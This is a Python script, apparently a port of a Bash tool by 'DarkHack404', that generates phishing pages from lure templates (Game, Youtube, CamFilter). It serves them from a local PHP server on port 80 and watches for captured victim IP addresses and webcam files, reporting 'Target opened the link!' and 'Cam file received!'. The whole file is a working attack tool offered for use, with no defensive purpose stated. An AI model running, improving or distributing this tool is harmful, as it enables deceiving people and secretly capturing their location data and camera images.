#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
TookTak – Python version
A tiny phishing-page generator + local PHP server.
Original Bash script by DarkHack404 → rewritten in Python.

Features
--------
• Colourful banner
• Template selection (Game, Youtube, CamFilter)
• Automatic placeholder replacement
• Starts php -S 0.0.0.0:80
• Watches ip.txt / Log.log
• Clean shutdown on Ctrl-C
"""

import os
import sys
import signal
import shutil
import subprocess
import socket
import time
from pathlib import Path
from threading import Thread

# ──────────────────────────────────────────────────────────────
# Colours (ANSI)
# ──────────────────────────────────────────────────────────────
R = "\033[1;92m\033[0;31m"   # Red-ish (used in original)
G = "\033[0;32m"            # Green
N = "\033[0m"               # Reset

# ──────────────────────────────────────────────────────────────
# Helper functions
# ──────────────────────────────────────────────────────────────
def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")

def print_banner():
    clear_screen()
    banner_lines = [
        f" {R} ______ ___ ___ _ __ _____ _ _ __ {N}",
        f" {R}|_ _/ _ \\ / _ \\| |/ / |_ _|/ \\ | |/ / {N}",
        f" {R} | || | | | | | | ' / | | / _ \\ | ' / {N}",
        f" {R} | || |_| | |_| | . \\ | |/ ___ \\| . \\ {N}",
        f" {R} |_| \\___/ \\___/|_|\\_\\ |_/_/   \\_\\_|\\_\\ {N}",
        f" {R} _________________________ {N}",
        f" {R} | ▄︻デ═══-一 {N}",
        f" {R} | TOOK TAK |{N}",
        f" {R} | Powered By: |{N}",
        f" {R} | DarkHack404 |{N}",
        f" {R} |_________________________|{N}",
        ""
    ]
    print("\n".join(banner_lines))

def check_php():
    if shutil.which("php") is None:
        print(f"{R}[-] PHP is required but not installed. Aborting.{N}")
        sys.exit(1)

def get_local_ip() -> str:
    """Return the first non-loopback IP address."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.255.255.255", 1))
        ip = s.getsockname()[0]
    except Exception:
        ip = "127.0.0.1"
    finally:
        s.close()
    return ip

def signal_handler(sig, frame):
    print(f"\n{R}[!] Stopping...{N}")
    stop_php()
    sys.exit(0)

def stop_php():
    # Kill all running php processes started by us
    subprocess.run(["pkill", "-f", "php -S"], stderr=subprocess.DEVNULL)

# ──────────────────────────────────────────────────────────────
# File generation
# ──────────────────────────────────────────────────────────────
def replace_in_file(src: Path, dst: Path, replacements: dict):
    content = src.read_text(encoding="utf-8")
    for old, new in replacements.items():
        content = content.replace(old, new)
    dst.write_text(content, encoding="utf-8")

def generate_payload(ip: str, template_choice: int, fest_name: str = "", yt_video_id: str = ""):
    link = f"http://{ip}"

    # ---- index.php (common for all templates) ----
    replace_in_file(
        Path("template.php"),
        Path("index.php"),
        {"forwarding_link": link}
    )

    # ---- HTML template ----
    if template_choice == 1:          # Game
        src = Path("Game.html")
        intermediate = Path("index3.html")
        final = Path("index2.html")
        replace_in_file(src, intermediate, {"forwarding_link": link})
        replace_in_file(intermediate, final, {"fes_name": fest_name})
    elif template_choice == 2:        # Youtube
        src = Path("Youtube.html")
        intermediate = Path("index3.html")
        final = Path("index2.html")
        replace_in_file(src, intermediate, {"forwarding_link": link})
        replace_in_file(intermediate, final, {"live_yt_tv": yt_video_id})
    else:                             # CamFilter
        src = Path("CamFilter.html")
        final = Path("index2.html")
        replace_in_file(src, final, {"forwarding_link": link})

    # Clean temporary intermediate file
    if Path("index3.html").exists():
        Path("index3.html").unlink()

# ──────────────────────────────────────────────────────────────
# Monitoring thread
# ──────────────────────────────────────────────────────────────
def monitor_files():
    print(f"\n{G}[*] Waiting for targets – press Ctrl+C to stop...{N}")
    while True:
        if Path("ip.txt").exists():
            print(f"\n{G}[+] Target opened the link!{N}")
            print(f"{G}[+] Local IP: {get_local_ip()}{N}")
            Path("ip.txt").unlink()
        if Path("Log.log").exists():
            print(f"\n{G}[+] Cam file received!{N}")
            Path("Log.log").unlink()
        time.sleep(0.5)

# ──────────────────────────────────────────────────────────────
# Server starter
# ──────────────────────────────────────────────────────────────
def start_php_server():
    print(f"{G}[+] Starting PHP server on 0.0.0.0:80 ...{N}")
    proc = subprocess.Popen(
        ["php", "-S", "0.0.0.0:80"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )
    time.sleep(2)          # give it a moment to bind
    ip = get_local_ip()
    link = f"http://{ip}"
    print(f"{G}[*] Direct link: {link}{N}")
    return proc

# ──────────────────────────────────────────────────────────────
# Template selection
# ──────────────────────────────────────────────────────────────
def select_template() -> tuple[int, str, str]:
    print("\n----- Choose a template ----")
    print(f"{G}[01] Game{N}")
    print(f"{G}[02] Youtube{N}")
    print(f"{G}[03] CamFilter{N}")

    choice = input(f"\n{G}[+] Choose a template [default 1]: {N}").strip()
    choice = choice if choice else "1"

    if choice not in ("1", "2", "3"):
        print(f"{R}[!] Invalid choice – try again{N}")
        return select_template()

    choice = int(choice)

    fest_name = ""
    yt_id = ""

    if choice == 1:
        fest_name = input(f"{G}[+] Festival name (for Game template): {N}").strip()
    elif choice == 2:
        yt_id = input(f"{G}[+] YouTube video ID (for Youtube template): {N}").strip()

    return choice, fest_name, yt_id

# ──────────────────────────────────────────────────────────────
# Main flow
# ──────────────────────────────────────────────────────────────
def main():
    signal.signal(signal.SIGINT, signal_handler)

    print_banner()
    check_php()

    template_id, fest_name, yt_id = select_template()

    ip = get_local_ip()
    generate_payload(ip, template_id, fest_name, yt_id)

    php_proc = start_php_server()

    # Start monitoring in a background thread
    monitor_thread = Thread(target=monitor_files, daemon=True)
    monitor_thread.start()

    try:
        php_proc.wait()
    except KeyboardInterrupt:
        pass
    finally:
        stop_php()

if __name__ == "__main__":
    main()
